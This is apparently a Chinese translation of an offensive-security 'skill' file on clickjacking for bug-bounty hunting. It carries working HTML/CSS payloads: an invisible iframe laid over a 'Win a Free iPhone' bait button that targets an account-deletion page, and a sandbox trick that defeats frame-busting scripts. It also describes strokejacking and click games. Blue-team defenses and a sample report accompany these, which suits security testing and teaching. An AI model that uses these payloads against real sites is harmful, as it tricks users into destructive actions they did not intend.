---
name: clickjacking-ui-redressing
title: 点击劫持（界面伪装）
description: 识别并利用点击劫持（UI Redressing）漏洞：恶意网站通过 iframe 嵌入目标应用，借助隐藏层诱骗受害者执行非预期操作（例如转账、删除账户或授予权限）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：beginner）
tags: [clickjacking, ui-redressing, iframe, bug-hunting, web-vulnerabilities, x-frame-options]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/clickjacking-ui-redressing/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 点击劫持（界面伪装）

## 使用场景
- 当目标应用程序缺少 `X-Frame-Options` 或 `Content-Security-Policy: frame-ancestors` HTTP 响应头时。
- 当你发现一个状态变更操作（例如“删除账户”按钮或“转账”表单）且该操作不需要重新输入密码认证时。
- 用于执行客户端攻击，将“缺失响应头”漏洞升级为高影响操作（漏洞赏金要求）。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：检测可框架性

```http
# 概念：如果应用程序允许自己被嵌入到完全不同的域中的 <iframe> 内，
# 那么它就容易受到界面伪装攻击。

# 1. 检查目标页面的 HTTP 响应头
HTTP/1.1 200 OK
# 注意以下响应头缺失：
# X-Frame-Options: DENY / SAMEORIGIN
# Content-Security-Policy: frame-ancestors 'none' / 'self'

# 2. 基础测试 HTML
# 将其保存到本地为 test.html，并在浏览器中打开。
<html>
    <body>
        <h1>Can I frame the target?</h1>
        <iframe src="https://target.com/settings" width="800" height="600"></iframe>
    </body>
</html>

# 如果 target.com/settings 能在 iframe 中成功加载，则点击劫持是可能的。
```

### 阶段 2：利用 Payload 构造

```html
<!-- 概念：我们必须将恶意的“点击这里”按钮完美对齐， -->
<!-- 完全覆盖在 iframe 内受害者不可见的“删除账户”按钮之上。 -->
<!-- 我们使用 CSS opacity 与绝对定位。 -->

<!DOCTYPE html>
<html>
<head>
    <style>
        /* 不可见的目标 iframe */
        iframe {
            position: absolute;
            top: 0;
            left: 0;
            width: 1000px;
            height: 800px;
            opacity: 0.0001; /* 测试时设为 0.5，真实攻击时设为 0.0001 */
            z-index: 2; /* iframe 位于诱饵按钮之上 */
        }
        
        /* 受害者以为自己在点击的可见诱饵 */
        .bait-button {
            position: absolute;
            /* 你必须调整这些值，使其与 iframe 中的目标按钮完美对齐 */
            top: 250px; 
            left: 100px; 
            z-index: 1; /* 诱饵位于 iframe 之下 */
            font-size: 20px;
            padding: 10px 20px;
            background-color: blue;
            color: white;
            cursor: pointer;
        }
    </style>
</head>
<body>
    <h1>Win a Free iPhone!</h1>
    <div class="bait-button">Click to Claim Prize!</div>
    
    <!-- 受害者在 target.com 上已认证，因此 iframe 会加载其真实个人资料 -->
    <iframe src="https://target.com/account/settings/delete"></iframe>
</body>
</html>
```

### 阶段 3：高级点击劫持（多步骤 / 表单填写）

```text
# 概念：如果操作要求受害者在点击“删除”之前输入其电子邮件呢？

# 1. 使用 Strokejacking（击键劫持）
# 攻击者将自有的输入字段放置在不可见 iframe 的下方。
# 受害者以为自己正在攻击者的“领取表单”中打字，但不可见的 iframe 捕获了击键。

# 2. 多步骤点击
# 如果操作需要勾选复选框并点击按钮，构建一个游戏（例如“点击移动的圆点 3 次”）。
# 使用 JavaScript 动态地将不可见 iframe 移动到用户光标下方，使其点击到确切必要的复选框。
```

### 阶段 4：绕过薄弱防御（防框架脚本）

```html
<!-- 概念：在 X-Frame-Options 之前，开发者使用 JavaScript“防框架”脚本 -->
<!-- `if (top.location != self.location) { top.location = self.location; }` -->

<!-- 绕过：使用 HTML5 iframe 沙箱显式禁用 iframe 内的 JavaScript 执行。 -->
<!-- 由于目标只要求受害者点击按钮，HTML 按钮仍会正常工作，但防框架脚本会崩溃。 -->

<iframe sandbox="allow-forms" src="https://target.com/settings"></iframe>
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[识别状态变更页面] --> B{响应是否缺少 X-Frame-Options？}
    B -->|是| C[测试基础 `<iframe>` 加载]
    C -->|加载成功| D[该操作是否为无需密码的单次点击？]
    C -->|拒绝连接| E[停止。已被现代浏览器默认策略缓解。]
    D -->|是| F[构建 PoC。对齐诱饵按钮。报告高危。]
    D -->|否| G[无法直接利用。记为低危发现。]
```


## 🔵 蓝队检测与防御
- **X-Frame-Options**：传统但极其健壮的标准。配置 Web 服务器在所有包含 HTML 的响应上发送 `X-Frame-Options: SAMEORIGIN` 或 `DENY`。
- **Content-Security-Policy (CSP)**：现代标准。`Content-Security-Policy: frame-ancestors 'self'` 取代 X-Frame-Options，阻止任何外部域在框架中渲染应用程序。
- **状态变更验证**：更改电子邮件或转账等操作应始终提示用户重新输入密码（或依赖绑定到当前可见会话的健壮 CSRF 令牌），从而显著提高单次点击界面伪装的难度。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 界面伪装（UI Redressing） | 用攻击者的 UI 覆盖应用程序，或诱骗用户与隐藏元素交互的正式术语 |
| X-Frame-Options | 一种 HTTP 响应头，专门用于声明是否允许浏览器在 `<frame>` 或 `<iframe>` 中渲染页面 |
| CSRF 与点击劫持 | CSRF 依赖在后台不可见地伪造 HTTP 请求。点击劫持依赖用户通过被劫持的物理鼠标点击，亲自发出合法的 HTTP 请求 |

## 输出格式
```
漏洞赏金报告：点击劫持导致账户删除
===========================================================
漏洞：界面伪装（点击劫持）
严重程度：中危（CVSS 6.5）
目标：GET /settings/profile

描述：
应用程序的 `/settings/profile` 页面缺少 `X-Frame-Options` 与 `Content-Security-Policy: frame-ancestors` 响应头。由于该页面上的“删除我的账户”按钮只需单击一次且无需密码确认，攻击者可以将此页面嵌入恶意 iframe 并执行界面伪装攻击。

复现步骤：
[附上概念验证 HTML 文件]
1. 在 target.com 上保持一个活跃的已认证会话。
2. 在完全不同的域中打开提供的 `clickjack_exploit.html` 文件。
3. 页面显示一个名为“点击红点”的游戏。
4. 点击中央红点会与覆盖层 iframe 中不可见的“删除我的账户”按钮完美对齐。
5. 账户立即被删除。

影响：
已认证用户访问第三方域时，会执行非预期的、严重的数据破坏。
```


## 💰 行业赏金支付统计（2024-2025）

| 公司/平台 | 总支付额 | 单笔最高 | 年份 |
|-----------------|------------|---------------|------|
| **Google VRP** | $17.1M | $250,000（CVE-2025-4609 Chrome 沙箱逃逸） | 2025 |
| **Microsoft** | $16.6M | （未披露） | 2024 |
| **Google VRP** | $11.8M | $100,115（Chrome MiraclePtr 绕过） | 2024 |
| **HackerOne（所有项目）** | $81M | $100,050（加密货币公司） | 2025 |
| **Meta/Facebook** | $2.3M | 最高 $300K（移动端代码执行） | 2024 |
| **Crypto.com（HackerOne）** | $2M 项目 | 最高 $2M | 2024 |
| **1Password（Bugcrowd）** | 最高 $1M | $1M（Bugcrowd 历史最高） | 2024 |
| **Samsung** | 最高 $1M | $1M（严重移动端漏洞） | 2025 |

**关键要点**：仅 Google 在 2025 年就支付了 $17.1M — 同比增长 40%。Microsoft 支付了 $16.6M。
行业支付得更多，而不是更少。HackerOne 上的平均严重漏洞赏金：$3,700（2023 年）。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[Clickjacking](https://owasp.org/www-community/attacks/Clickjacking)
- PortSwigger：[Clickjacking vulnerabilities](https://portswigger.net/web-security/clickjacking)
- W3C：[CSP frame-ancestors directive](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/clickjacking-ui-redressing/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
